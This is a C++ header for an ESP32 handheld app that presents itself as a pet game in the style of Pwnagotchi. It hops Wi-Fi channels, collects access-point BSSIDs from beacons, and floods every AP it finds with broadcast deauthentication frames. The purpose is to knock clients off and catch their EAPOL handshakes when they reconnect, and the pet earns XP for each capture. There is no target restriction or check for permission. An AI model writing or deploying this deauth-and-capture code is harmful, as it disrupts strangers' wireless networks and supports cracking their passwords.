// =============================================================================
//  PwnagotchiApp.h  -  Autonomous handshake-hunting mode (pwnagotchi-style).
//     Hops channels, harvests AP BSSIDs from beacons, fires broadcast deauths
//     to kick clients, and listens for the EAPOL frames they emit when they
//     reconnect. Captures are logged and feed the phantom pet's mood + XP.
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include "core/Storage.h"
#include "WifiCommon.h"
extern "C" {
  #include "esp_wifi.h"
}

class PwnagotchiApp : public App {
public:
    PwnagotchiApp() { title = "Pwn"; _self = this; }

    void onEnter() override {
        _nAp = 0; _hs = 0; _logged = 0; _chIdx = 0; _ch = CHANS[0];
        _tHop = _tDeauth = _tFace = millis(); _lastHs = 0;
        WifiCtl::beginRaw(_ch);
        esp_wifi_set_promiscuous_rx_cb(&cb);
        markDirty();
    }
    void onExit() override {
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        WifiCtl::stop();
    }

    App* tick(Btn b) override {
        if (b == Btn::Back) return BACK;
        if (b == Btn::Select || b == Btn::Alt) { _run = !_run; markDirty(); }

        uint32_t now = millis();

        if (_run) {
            // fire broadcast deauths at APs on the current channel
            if (now - _tDeauth >= 120) {
                _tDeauth = now;
                static const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
                uint8_t buf[40];
                for (int i = 0; i < _nAp; ++i) {
                    if (_apCh[i] != _ch) continue;
                    int len = WifiCtl::buildDeauth(buf, _ap[i], bcast, 7);
                    WifiCtl::send(buf, len);
                }
            }
            // hop channels across the common set
            if (now - _tHop >= 2500) {
                _tHop = now;
                _chIdx = (_chIdx + 1) % CHANS_N;
                _ch = CHANS[_chIdx];
                WifiCtl::setChannel(_ch);
                markDirty();
            }
        }

        // flush new handshakes to flash + reward the pet
        while (_logged < _hs && _logged < MAXB) {
            Storage::appendLine("/eapol.log", _apLog[_logged]);
            settings.addXp(10);
            _logged++;
            _lastHs = now;
            markDirty();
        }

        if (now - _tFace >= 600) { _tFace = now; _blink ^= 1; markDirty(); }
        return nullptr;
    }

    void draw() override {
        const Palette& p = theme();
        char hdr[24]; snprintf(hdr, sizeof(hdr), "Pwn c%d", _ch);
        UI::header(hdr);
        M5.Display.fillRect(0, UI::bodyTop(), SCREEN_W, UI::bodyHeight(), p.bg);
        M5.Display.setFont(&fonts::Font0);

        bool excited = (_hs > 0 && millis() - _lastHs < 3000);
        const char* face = !_run    ? "(-.-) zZ"
                          : excited  ? "(^o^)/"
                          : _nAp     ? (_blink ? "(o_o)" : "(o o)")
                                     : "(._.)";
        const char* mood = !_run    ? "sleeping"
                          : excited  ? "GOT A HANDSHAKE!"
                          : _nAp     ? "hunting..."
                                     : "looking for APs";

        M5.Display.setTextDatum(middle_center);
        M5.Display.setTextColor(excited ? (p.good==p.bg?p.text:p.good) : p.text, p.bg);
        M5.Display.setTextSize(3);
        M5.Display.drawString(face, SCREEN_W/2, UI::bodyTop()+24);

        M5.Display.setTextSize(1);
        M5.Display.setTextColor(p.textDim, p.bg);
        M5.Display.drawString(mood, SCREEN_W/2, UI::bodyTop()+54);

        M5.Display.setTextColor(p.text, p.bg);
        char s[32]; snprintf(s, sizeof(s), "APs %d   pwned %lu",
                             _nAp, (unsigned long)_hs);
        M5.Display.drawString(s, SCREEN_W/2, UI::bodyTop()+70);

        UI::footer("-", _run ? "Pause" : "Start", "Back");
    }

private:
    static constexpr int MAXA = 32;   // tracked APs
    static constexpr int MAXB = 48;   // logged handshakes
    static constexpr uint8_t CHANS[] = {1, 6, 11, 3, 8};
    static constexpr int CHANS_N = (int)(sizeof(CHANS)/sizeof(CHANS[0]));

    static void cb(void* buf, wifi_promiscuous_pkt_type_t type) {
        if (!_self) return;
        auto* pkt = (wifi_promiscuous_pkt_t*)buf;
        const uint8_t* pl = pkt->payload;
        uint8_t fc = pl[0];
        uint8_t ty = (fc >> 2) & 3;

        if (fc == 0x80) {                         // beacon -> track the AP
            const uint8_t* bssid = pl + 16;
            for (int i = 0; i < _self->_nAp; ++i)
                if (memcmp(_self->_ap[i], bssid, 6) == 0) return;
            if (_self->_nAp < MAXA) {
                memcpy(_self->_ap[_self->_nAp], bssid, 6);
                _self->_apCh[_self->_nAp] = _self->_ch;
                _self->_nAp++;
            }
            return;
        }

        if (ty != 2) return;                      // data frames for EAPOL
        int hdr = 24;
        if ((fc >> 4) & 0x08) hdr += 2;           // QoS
        if (pl[hdr]!=0xAA || pl[hdr+1]!=0xAA || pl[hdr+6]!=0x88 || pl[hdr+7]!=0x8E)
            return;
        const uint8_t* b = pl + 16;               // BSSID (addr3)
        char mac[18];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 b[0],b[1],b[2],b[3],b[4],b[5]);
        for (int i = 0; i < _self->_hs && i < MAXB; ++i)
            if (strcmp(_self->_apLog[i], mac) == 0) return;
        if (_self->_hs < MAXB) strcpy(_self->_apLog[_self->_hs], mac);
        _self->_hs++;
    }

    inline static PwnagotchiApp* _self = nullptr;
    uint8_t _ap[MAXA][6];
    uint8_t _apCh[MAXA];
    char    _apLog[MAXB][18];
    volatile int _nAp = 0;
    volatile uint32_t _hs = 0;
    int _logged = 0;
    uint8_t _ch = 1;
    int  _chIdx = 0;
    bool _run = true, _blink = false;
    uint32_t _tHop = 0, _tDeauth = 0, _tFace = 0, _lastHs = 0;
};
